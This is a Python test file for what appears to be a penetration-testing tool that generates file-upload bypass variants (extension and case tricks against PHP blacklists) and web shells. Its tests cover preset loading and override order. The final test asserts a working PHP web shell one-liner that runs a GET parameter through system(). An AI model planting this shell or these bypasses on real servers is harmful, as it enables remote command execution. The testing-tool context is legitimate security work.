from __future__ import annotations

from pathlib import Path

from upload_tui.core.model import UploadPayload
from upload_tui.core.pipeline import run_pipeline
from upload_tui.core.recommender import recommend
from upload_tui.core.registry import Registry
from upload_tui.webshell.spec import WebshellSpec


def _write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def test_user_transform_appended_and_visible_in_panel_and_recommendations(tmp_path):
    user_dir = tmp_path / "user"
    _write(
        user_dir / "transforms.yaml",
        """
transforms:
  - id: custom_append_example
    name: 示例自定义后缀
    category: extension
    description: 在文件名后追加 .example，仅为骨架扩展示例。
    applicable_when: [ext_blacklist_php]
    parser_scope: [php, apache, nginx, generic]
    example: shell.php -> shell.php.example
    risk_note: 仅用于验证自定义预设加载。
    ops:
      - type: filename_suffix
        value: ".example"
""",
    )
    registry = Registry(project_dir=tmp_path / "project", user_dir=user_dir)
    assert registry.warnings == []
    transform = registry.get_transform("custom_append_example")
    assert transform is not None and transform.source == "custom"
    assert "custom_append_example" in registry.custom_transform_ids
    result = run_pipeline(UploadPayload(), [transform])
    assert result.variant.filename == "shell.php.example"
    rec = recommend(registry, ["ext_blacklist_php"], "php", [])
    assert "custom_append_example" in [item.transform.id for item in rec.items if item.relevant]


def test_user_overrides_project_and_builtin_presets(tmp_path):
    project = tmp_path / "project"
    user = tmp_path / "user"
    _write(
        project / "presets" / "transforms.yaml",
        """
transforms:
  - id: layered_transform
    name: 项目版
    category: extension
    description: 项目层
    applicable_when: [ext_blacklist_php]
    parser_scope: [generic]
    ops:
      - type: filename_suffix
        value: ".project"
""",
    )
    _write(
        user / "transforms.yaml",
        """
transforms:
  - id: layered_transform
    name: 用户版
    category: extension
    description: 用户层
    applicable_when: [ext_blacklist_php]
    parser_scope: [generic]
    ops:
      - type: filename_suffix
        value: ".user"
""",
    )
    _write(
        project / "presets" / "assumptions.yaml",
        """
assumptions:
  - id: custom_hypothesis
    name: 项目假设
    description: 项目层先加载
    recommended_transforms: [layered_transform]
""",
    )
    _write(
        user / "assumptions.yaml",
        """
assumptions:
  - id: custom_hypothesis
    name: 用户假设
    description: 用户层覆盖
    recommended_transforms: [layered_transform, ext_case_mix]
""",
    )
    registry = Registry(project_dir=project, user_dir=user)
    assert registry.get_transform("layered_transform").name == "用户版"
    assert registry.get_assumption("custom_hypothesis").name == "用户假设"
    assert registry.get_assumption("custom_hypothesis").recommended_transforms == [
        "layered_transform",
        "ext_case_mix",
    ]


def test_builtin_transform_id_cannot_be_replaced_by_user_yaml(tmp_path):
    user = tmp_path / "user"
    _write(
        user / "transforms.yaml",
        """
transforms:
  - id: ext_case_mix
    name: 覆盖尝试
    category: extension
    description: 不应覆盖内置实现
    applicable_when: [ext_blacklist_php]
    parser_scope: [generic]
    ops:
      - type: filename_suffix
        value: ".override"
""",
    )
    registry = Registry(project_dir=tmp_path / "project", user_dir=user)
    assert registry.get_transform("ext_case_mix").name == "大小写混合（.PHP）"
    assert any("内置技术重名" in warning for warning in registry.warnings)


def test_bad_yaml_is_reported_not_fatal(tmp_path):
    user = tmp_path / "user"
    _write(user / "transforms.yaml", "transforms:\n  - id: [broken\n")
    registry = Registry(project_dir=tmp_path / "project", user_dir=user)
    assert len(registry.transforms) >= 55
    assert any("格式错误" in warning for warning in registry.warnings)


def test_webshell_yaml_functions_and_snippets_are_loaded(tmp_path):
    user = tmp_path / "user"
    _write(
        user / "webshell.yaml",
        """
functions:
  php: [custom_function_example]
snippets:
  - id: custom_ref
    name: 自定义参考
    language: php
    skeleton: "<?php __FUNC__(__PARAM__); ?>"
    description: 仅为自定义参考骨架。
    prerequisites: [授权测试环境]
    risk_note: 占位符需自行替换。
""",
    )
    registry = Registry(project_dir=tmp_path / "project", user_dir=user)
    assert registry.warnings == []
    assert "custom_function_example" in registry.webshell.functions_for("php")
    assert [snippet.id for snippet in registry.webshell.snippets] == ["custom_ref"]
    # The generator remains independent of webshell.yaml snippets.
    assert registry.webshell.generate(WebshellSpec()).skeleton == (
        "<?php $x=$_GET['cmd']; system($x); ?>"
    )
